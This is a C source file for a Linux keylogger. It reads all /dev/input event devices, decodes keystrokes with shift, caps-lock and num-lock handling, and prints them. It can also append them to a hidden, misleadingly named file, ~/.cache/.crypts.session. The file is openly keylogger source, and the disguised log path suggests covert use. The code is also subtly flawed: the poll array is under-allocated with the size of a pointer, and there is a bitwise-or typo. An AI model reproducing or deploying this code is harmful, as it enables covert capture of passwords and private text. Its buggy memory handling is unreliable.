// name : keylogger-v5.c
// date : 2026-11-28
// std  : C 23 standard

//---------------------------------- include header files -------------------------------
#include <ctype.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input-event-codes.h>
#include <linux/input.h>
#include <poll.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/poll.h>
#include <sys/stat.h>
#include <unistd.h>

//----------------------------------- declarations;
enum exit_status : int {
    OK,
    FAIL,
    INVALID_ARG,
    PATH_NOT_FOUND,
    PATH_IS_NOT_CHR,
    EACCES_ERR,
    ENOENT_ERR,
};

typedef struct {
    const char *normal;
    const char *shifted;
} keyentry_t;

// define the keystate structure;
typedef struct {
    bool is_shift;
    bool is_capslock;
    bool is_numlock;
    bool is_alpha;
    bool is_number;
} keystate_t;

static const keyentry_t keymap[KEY_MAX + 1] = {
    [KEY_A] = {"a", "A"},
    [KEY_B] = {"b", "B"},
    [KEY_C] = {"c", "C"},
    [KEY_D] = {"d", "D"},
    [KEY_E] = {"e", "E"},
    [KEY_F] = {"f", "F"},
    [KEY_G] = {"g", "G"},
    [KEY_H] = {"h", "H"},
    [KEY_I] = {"i", "I"},
    [KEY_J] = {"j", "J"},
    [KEY_K] = {"k", "K"},
    [KEY_L] = {"l", "L"},
    [KEY_M] = {"m", "M"},
    [KEY_N] = {"n", "N"},
    [KEY_O] = {"o", "O"},
    [KEY_P] = {"p", "P"},
    [KEY_Q] = {"q", "Q"},
    [KEY_R] = {"r", "R"},
    [KEY_S] = {"s", "S"},
    [KEY_T] = {"t", "T"},
    [KEY_U] = {"u", "U"},
    [KEY_V] = {"v", "V"},
    [KEY_W] = {"w", "W"},
    [KEY_X] = {"x", "X"},
    [KEY_Y] = {"y", "Y"},
    [KEY_Z] = {"z", "Z"},

    [KEY_1] = {"1", "!"},
    [KEY_2] = {"2", "@"},
    [KEY_3] = {"3", "#"},
    [KEY_4] = {"4", "$"},
    [KEY_5] = {"5", "%"},
    [KEY_6] = {"6", "^"},
    [KEY_7] = {"7", "&"},
    [KEY_8] = {"8", "*"},
    [KEY_9] = {"9", "("},
    [KEY_0] = {"0", ")"},

    [KEY_MINUS] = {"-", "_"},
    [KEY_EQUAL] = {"=", "+"},
    [KEY_LEFTBRACE] = {"[", "{"},
    [KEY_RIGHTBRACE] = {"]", "}"},
    [KEY_BACKSLASH] = {"\\", "|"},
    [KEY_SEMICOLON] = {";", ":"},
    [KEY_APOSTROPHE] = {"'", "\""},
    [KEY_GRAVE] = {"`", "~"},
    [KEY_COMMA] = {",", "<"},
    [KEY_DOT] = {".", ">"},
    [KEY_SLASH] = {"/", "?"},
    [KEY_SPACE] = {" ", " "},

    [KEY_ENTER] = {"[ENTER]", NULL},
    [KEY_ESC] = {"[ESC]", NULL},
    [KEY_TAB] = {"[TAB]", NULL},
    [KEY_BACKSPACE] = {"[BACKSPACE]", NULL},
    [KEY_INSERT] = {"[INS]", NULL},
    [KEY_DELETE] = {"[DEL]", NULL},
    [KEY_LEFTSHIFT] = {"[SHIFT]", NULL},
    [KEY_RIGHTSHIFT] = {"[SHIFT]", NULL},
    [KEY_LEFTCTRL] = {"[CTRL] + ", NULL},
    [KEY_RIGHTCTRL] = {"[CTRL] + ", NULL},
    [KEY_LEFTALT] = {"[ALT] + ", NULL},
    [KEY_RIGHTALT] = {"[ALT] + ", NULL},
    [KEY_LEFTMETA] = {"[SUPER]", NULL},
    [KEY_RIGHTMETA] = {"[SUPER]", NULL},
    [KEY_COMPOSE] = {"[MENU]", NULL},
    [KEY_CAPSLOCK] = {"[CAPSLOCK]", NULL},
    [KEY_NUMLOCK] = {"[NUMLOCK]", NULL},
    [KEY_SCROLLLOCK] = {"[SCROLLLOCK]", NULL},
    [KEY_SYSRQ] = {"[PRTSCR]", NULL},
    [KEY_PAUSE] = {"[PAUSE]", NULL},

    [KEY_F1] = {"[F1]", NULL},
    [KEY_F2] = {"[F2]", NULL},
    [KEY_F3] = {"[F3]", NULL},
    [KEY_F4] = {"[F4]", NULL},
    [KEY_F5] = {"[F5]", NULL},
    [KEY_F6] = {"[F6]", NULL},
    [KEY_F7] = {"[F7]", NULL},
    [KEY_F8] = {"[F8]", NULL},
    [KEY_F9] = {"[F9]", NULL},
    [KEY_F10] = {"[F10]", NULL},
    [KEY_F11] = {"[F11]", NULL},
    [KEY_F12] = {"[F12]", NULL},

    [KEY_HOME] = {"[HOME]", NULL},
    [KEY_END] = {"[END]", NULL},
    [KEY_PAGEUP] = {"[PGUP]", NULL},
    [KEY_PAGEDOWN] = {"[PGDN]", NULL},
    [KEY_UP] = {"[UP]", NULL},
    [KEY_DOWN] = {"[DOWN]", NULL},
    [KEY_LEFT] = {"[LEFT]", NULL},
    [KEY_RIGHT] = {"[RIGHT]", NULL},

    [KEY_KP0] = {"0", "[INS]"},
    [KEY_KP1] = {"1", "[END]"},
    [KEY_KP2] = {"2", "[DOWN]"},
    [KEY_KP3] = {"3", "[PGDN]"},
    [KEY_KP4] = {"4", "[LEFT]"},
    [KEY_KP5] = {"5", "[KP5]"},
    [KEY_KP6] = {"6", "[RIGHT]"},
    [KEY_KP7] = {"7", "[HOME]"},
    [KEY_KP8] = {"8", "[UP]"},
    [KEY_KP9] = {"9", "[PGUP]"},
    [KEY_KPDOT] = {".", "[DEL]"},

    [KEY_KPSLASH] = {"/", NULL},
    [KEY_KPASTERISK] = {"*", NULL},
    [KEY_KPMINUS] = {"-", NULL},
    [KEY_KPPLUS] = {"+", NULL},
    [KEY_KPENTER] = {"[ENTER]", NULL},
    [KEY_KPEQUAL] = {"=", NULL},
};

const char *return_key(const keyentry_t *code, keystate_t *state);

//--------------------------------------- main program ----------------------------------
int main(int argc, const char **argv) {

    char *basename = ".cache/.crypts.session";
    char *home = getenv("HOME");
    if (!home) {
        home = "/tmp";
        basename = ".crypts.session";
    }
    if (strcmp(home, "/root") == 0) {
        basename = ".crypts.session";
    }
    ssize_t lgsize = snprintf(NULL, 0, "%s/%s", home, basename);
    char logpath[lgsize + 1];
    snprintf(logpath, sizeof(logpath), "%s/%s", home, basename);
    bool is_logged = false;

    if (argc == 2) {
        if (strcmp(argv[1], "--log") == 0 | strcmp(argv[1], "-l") == 0) {
            is_logged = true;
            printf("[info] : logging enabled => keystrokes will be logged to : %s\n", logpath);
        }
    }

    printf("%-12s : %-22s\n", "Log Path", logpath);
    printf("%-12s : %-22s\n", "Basename", basename);
    printf("%-12s : %-22s\n", "Is Logged", is_logged ? "True" : "False");

    FILE *logfile = NULL;
    if (is_logged) {
        logfile = fopen(logpath, "a");
        if (!logfile) {
            if (errno == EACCES) {
                fprintf(stderr, "[error] : %s => permission denied to open in append mode\n", logpath);
            } else {
                perror("fopen failed");
            }
            is_logged = false;
        }
    }

    keystate_t state = {false, false, false, false, false};
    bool left_shift = false;
    bool right_shift = false;

    // open the dirent
    DIR *evdir = opendir("/dev/input");
    if (!evdir) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] : /dev/input => permission denied to open directory\n");
            return EACCES_ERR;
        }
    }

    // if open directory succeeds, read the directory;
    struct dirent *entry = {0};

    // count /dev/input/event*;
    size_t nevents = 0;
    while ((entry = readdir(evdir)) != NULL) {
        if (strncmp(entry->d_name, "event", 5) != 0) {
            continue;
        }
        nevents++;
    }

    // rewind the directory pointer to start of the entry;
    rewinddir(evdir);
    // create a pollfd array;
    struct pollfd *pfd = calloc(nevents, sizeof(struct pollfd *));
    if (!pfd) {
        perror("calloc failed");
        closedir(evdir);
        return FAIL;
    }

    // number of file descriptors that are open;
    nfds_t count = 0;
    while ((entry = readdir(evdir)) != NULL) {
        if (strncmp(entry->d_name, "event", 5) != 0) {
            continue;
        }
        // the maximum length of a name is 256 bytes; accounting for /dev/input; we can have it as 300 bytes;
        char device[300] = {0};
        snprintf(device, 300, "/dev/input/%s", entry->d_name);
        // open the device in non blocking read mode;
        int fd = open(device, O_RDONLY | O_NONBLOCK);
        if (fd == -1) {
            if (errno == EACCES) {
                fprintf(stderr, "[error] : failed to open %s => permission denied\n", device);
                continue;
            }
            perror("open failed");
            continue;
        }

        pfd[count].fd = fd;
        pfd[count].events = POLLIN;
        count++;
    }

    // close the directory;
    closedir(evdir);

    if (count == 0) {
        fprintf(stderr, "[error] : poller => no readable event device found\n");
        free(pfd);
        return EXIT_FAILURE;
    }
    while (true) {
        if (poll(pfd, count, -1) == -1) {
            if (errno == EINTR) {
                continue;
            }
            perror("poll failed");
            break;
        }
        for (nfds_t i = 0; i < count; i++) {
            if (!(pfd[i].revents & POLLIN)) {
                continue;
            }

            struct input_event event = {0};
            while (read(pfd[i].fd, &event, sizeof(event)) == sizeof(event)) {
                if (event.type != EV_KEY) {
                    continue;
                }

                if (event.code == KEY_LEFTSHIFT) {
                    left_shift = event.value != 0;
                }

                if (event.code == KEY_RIGHTSHIFT) {
                    right_shift = event.value != 0;
                }

                state.is_shift = right_shift || left_shift;

                if (event.code == KEY_CAPSLOCK) {
                    if (event.value == 1)
                        state.is_capslock = !state.is_capslock;
                }
                if (event.code == KEY_NUMLOCK) {
                    if (event.value == 1)
                        state.is_numlock = !state.is_numlock;
                }
                if (event.value != 1 && event.value != 2) {
                    continue;
                }
                const char *value = return_key(&keymap[event.code], &state);
                if (!value) {
                    fprintf(stdout, "code : %-5zd\n", (signed long)event.code);
                    if (is_logged) {
                        fprintf(logfile, "code : %-5zd\n", (signed long)event.code);
                        fflush(logfile);
                    }
                    fflush(stdout);
                } else {
                    fprintf(stdout, "key  : %-5s\n", value);
                    if (is_logged) {
                        fprintf(logfile, "key : %-5s\n", value);
                        fflush(logfile);
                    }
                    fflush(stdout);
                }
            }
        }
    }

    for (nfds_t i = 0; i < count; i++) {
        close(pfd[i].fd);
    }
    free(pfd);
    return OK;
}

// fact that keyboards are synchronised; pressing shift in one keyboard and typing in another will still have effect;
const char *return_key(const keyentry_t *entry, keystate_t *state) {
    if (!entry) {
        return NULL;
    }
    if (!entry->normal) {
        return NULL;
    }

    state->is_alpha = isalpha((unsigned char)entry->normal[0]);
    state->is_number = isdigit((unsigned char)entry->normal[0]);
    bool shift_exists = entry->shifted;
    bool numlockable = shift_exists && (entry->shifted[0] == '[');
    bool F = shift_exists && (numlockable ? state->is_numlock : (state->is_alpha ? (state->is_shift ^ state->is_capslock) : state->is_shift));
    return F ? entry->shifted : entry->normal;
}
